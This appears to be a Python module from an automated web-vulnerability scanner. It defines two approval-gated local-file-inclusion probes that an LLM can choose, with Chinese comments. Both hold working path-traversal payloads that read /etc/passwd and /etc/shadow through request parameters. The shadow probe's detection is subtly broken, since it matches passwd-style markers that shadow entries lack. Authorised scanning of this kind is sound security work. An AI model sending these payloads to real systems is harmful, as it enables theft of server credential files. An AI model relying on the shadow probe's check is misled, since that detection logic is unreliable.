"""lfi_traversal_probe：本地文件包含验证型攻击函数（中危，需人工审批）。

验证逻辑：对候选参数注入路径穿越载荷读取 /etc/passwd，
响应出现 root:x:0:0 口令文件特征行即判定命中。
只读 GET，但主动读取服务器文件系统，影响面大于布尔/反射探测，
故归中危：run_scan 不自动执行，产出审批单等待人工批准/否决。

v0.2.0：出站改走 `gateway.send_attack()`。
"""
from __future__ import annotations

from webvuln.contracts.attack import AttackFunction, register_attack
from webvuln.models.schemas import (
    AttackFunctionMeta, AttackResult, FindingCandidate, HttpSpec, RiskLevel,
    VulnType, now_iso,
)

TRAVERSAL_PAYLOAD = "../../../../etc/passwd"
OS_INDICATOR = "root:x:0:0:"


@register_attack
class LFITraversalProbe(AttackFunction):
    meta = AttackFunctionMeta(
        name="lfi_traversal_probe",
        vuln_type=VulnType.LFI,
        risk_level=RiskLevel.MEDIUM,
        reversible=True,
        side_effects="只读一次 GET 请求，路径穿越读取服务器文件系统",
        expected_signal="响应体出现 root:x:0:0: 口令文件特征行",
    )

    def execute(self, gateway, candidate: FindingCandidate, base: HttpSpec,
                decision_id: str) -> AttackResult:
        spec = base.model_copy(update={
            "params": {**base.params,
                       candidate.parameter: base.params.get(candidate.parameter, "") + TRAVERSAL_PAYLOAD}
        })
        resp = gateway.send_attack(spec)
        idx = resp.body.find(OS_INDICATOR)
        matched = idx >= 0
        if matched:
            excerpt = resp.body[max(0, idx - 40): idx + len(OS_INDICATOR) + 40]
        else:
            excerpt = resp.body[:400]
        return AttackResult(
            decision_id=decision_id,
            request=spec,
            response_status=resp.status_code,
            response_excerpt=excerpt[:400],
            matched=matched,
            executed_at=now_iso(),
        )


SENSITIVE_FILE_PAYLOAD = "../../../../etc/shadow"
SENSITIVE_FILE_INDICATORS = ("root:x:0:0:", "daemon:x:", "www-data:x:")


@register_attack
class LFISensitiveFileProbe(AttackFunction):
    """敏感文件直探（v1.1.5）：直接尝试读取 `/etc/shadow` 一类口令文件。

    与 `lfi_traversal_probe`（读 `/etc/passwd`）互为白名单变体，让 LLM 可以在
    同一类型里按证据选择不同载荷；同样只读 GET、需人工审批。
    """

    meta = AttackFunctionMeta(
        name="lfi_sensitive_file_probe",
        vuln_type=VulnType.LFI,
        risk_level=RiskLevel.MEDIUM,
        reversible=True,
        side_effects="1 次只读 GET 请求，尝试读取服务器口令文件 /etc/shadow",
        expected_signal="响应体出现口令文件特征行（root:x:0:0: / daemon:x: 等）",
        signal_tags=("敏感文件", "sensitive_file", "shadow", "直探"),
    )

    def execute(self, gateway, candidate: FindingCandidate, base: HttpSpec,
                decision_id: str) -> AttackResult:
        spec = base.model_copy(update={
            "params": {**base.params,
                       candidate.parameter: SENSITIVE_FILE_PAYLOAD}
        })
        resp = gateway.send_attack(spec)
        hit = next((marker for marker in SENSITIVE_FILE_INDICATORS
                    if marker in resp.body), "")
        idx = resp.body.find(hit) if hit else -1
        excerpt = (resp.body[max(0, idx - 40): idx + len(hit) + 80]
                   if hit else resp.body[:400])
        return AttackResult(
            decision_id=decision_id,
            request=spec,
            response_status=resp.status_code,
            response_excerpt=(
                f"[判定] 命中口令文件特征「{hit}」\n" if hit
                else "[判定] 未命中口令文件特征\n"
            ) + excerpt[:360],
            matched=bool(hit),
            executed_at=now_iso(),
        )
